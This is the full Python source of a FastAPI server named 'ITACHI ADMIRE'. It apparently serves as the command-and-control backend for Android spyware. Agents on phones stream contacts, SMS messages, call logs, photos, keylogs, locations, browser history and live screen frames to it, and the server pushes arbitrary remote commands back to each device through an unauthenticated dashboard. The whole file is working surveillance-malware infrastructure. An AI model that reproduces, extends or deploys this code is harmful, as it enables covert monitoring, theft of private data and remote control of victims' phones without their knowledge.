import asyncio, json, os
from typing import Any
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, Request, HTTPException
from fastapi.responses import FileResponse, JSONResponse

app = FastAPI(title="ITACHI ADMIRE")

# ─── in-memory store (resets on redeploy — fine for now) ───
devices: dict[str, dict] = {}       # device_id -> state
data: dict[str, dict[str, list]] = {}  # device_id -> kind -> items
agents: dict[str, WebSocket] = {}
viewers: dict[str, set[WebSocket]] = {}

KINDS = {"contacts","messages","calls","gallery_photo","gallery_screenshot",
         "usage","files","wifi","browser","locations","apps","keylog","sim_alert"}

def blank_data():
    return {k: [] for k in KINDS}

def blank_state():
    return {"status": "offline", "last_seen": None}

async def broadcast(device_id: str, msg: dict):
    raw = json.dumps(msg)
    for ws in list(viewers.get(device_id, set())):
        try:
            await ws.send_text(raw)
        except Exception:
            viewers[device_id].discard(ws)

@app.get("/health")
async def health():
    return {"ok": True, "app": "ITACHI ADMIRE"}

# ─── dashboard APIs ────────────────────────────────────────
@app.get("/api/devices")
async def list_devices():
    out = []
    for did, st in devices.items():
        out.append({"id": did, "device_uid": did, **st})
    out.sort(key=lambda d: d.get("last_seen") or 0, reverse=True)
    return out

@app.get("/api/devices/{device_id}/{kind}")
async def get_data(device_id: str, kind: str, kind2: str = None, request: Request = None):
    if kind == "battery":
        st = devices.get(device_id, {})
        return {"level": st.get("battery", 0), "capacity": None,
                "charging": st.get("battery_status") == "Charging",
                "status": st.get("battery_status") or "—"}
    if kind == "sim":
        st = devices.get(device_id, {})
        return {"sim1": st.get("sim1"), "sim2": st.get("sim2"), "network": st.get("network")}
    if kind == "gallery":
        sub = request.query_params.get("kind", "photo") if request else "photo"
        return data.get(device_id, blank_data()).get(f"gallery_{sub}", [])
    return data.get(device_id, blank_data()).get(kind, [])

@app.post("/api/devices/{device_id}/command")
async def send_command(device_id: str, request: Request):
    body = await request.json()
    ws = agents.get(device_id)
    cmd = {"type": "command", "id": os.urandom(8).hex(),
           "command": body.get("type"), "payload": body.get("payload", {})}
    if ws:
        try:
            await ws.send_text(json.dumps(cmd))
            return {"command_id": cmd["id"], "status": "sent"}
        except Exception:
            pass
    return {"command_id": cmd["id"], "status": "pending"}

# ─── websockets ────────────────────────────────────────────
@app.websocket("/ws/agent")
async def ws_agent(ws: WebSocket, device_id: str):
    await ws.accept()
    devices.setdefault(device_id, blank_state())
    devices[device_id]["status"] = "online"
    devices[device_id]["last_seen"] = int(__import__("time").time() * 1000)
    data.setdefault(device_id, blank_data())
    agents[device_id] = ws
    await broadcast(device_id, {"type": "state", "state": devices[device_id]})
    try:
        while True:
            raw = await ws.receive_text()
            try:
                msg = json.loads(raw)
            except Exception:
                continue
            t = msg.get("type")
            if t == "heartbeat":
                st = devices[device_id]
                st["last_seen"] = int(__import__("time").time() * 1000)
                for k in ("model","android_ver","sim1","sim2","network",
                          "battery","battery_status","avatar_url"):
                    if k in msg:
                        st[k] = msg[k]
                await broadcast(device_id, {"type": "state", "state": st})
            elif t == "frame":
                await broadcast(device_id, {"type": "frame",
                                            "jpeg_b64": msg.get("jpeg_b64", ""),
                                            "seq": msg.get("seq", 0)})
            elif t == "data":
                kind = msg.get("kind")
                if kind in data.get(device_id, {}):
                    bucket = data[device_id][kind]
                    for item in msg.get("items", []):
                        bucket.insert(0, {**item, "_ts": int(__import__("time").time() * 1000)})
                    data[device_id][kind] = bucket[:500]
                    await broadcast(device_id, {"type": "data", "kind": kind,
                                                "items": msg.get("items", [])})
    except WebSocketDisconnect:
        pass
    finally:
        agents.pop(device_id, None)
        if device_id in devices:
            devices[device_id]["status"] = "offline"
            await broadcast(device_id, {"type": "state", "state": devices[device_id]})

@app.websocket("/ws/dashboard")
async def ws_dashboard(ws: WebSocket, device_id: str):
    await ws.accept()
    viewers.setdefault(device_id, set()).add(ws)
    try:
        await ws.send_text(json.dumps({
            "type": "snapshot",
            "state": devices.get(device_id, blank_state()),
            "data": data.get(device_id, blank_data()),
        }))
        while True:
            raw = await ws.receive_text()
            try:
                msg = json.loads(raw)
            except Exception:
                continue
            if msg.get("type") == "command":
                a = agents.get(device_id)
                if a:
                    await a.send_text(json.dumps({
                        "type": "command",
                        "id": os.urandom(8).hex(),
                        "command": msg.get("command"),
                        "payload": msg.get("payload", {}),
                    }))
    except WebSocketDisconnect:
        pass
    finally:
        viewers.get(device_id, set()).discard(ws)

# ─── serve dashboard ───────────────────────────────────────
@app.get("/")
async def index():
    return FileResponse("index.html")
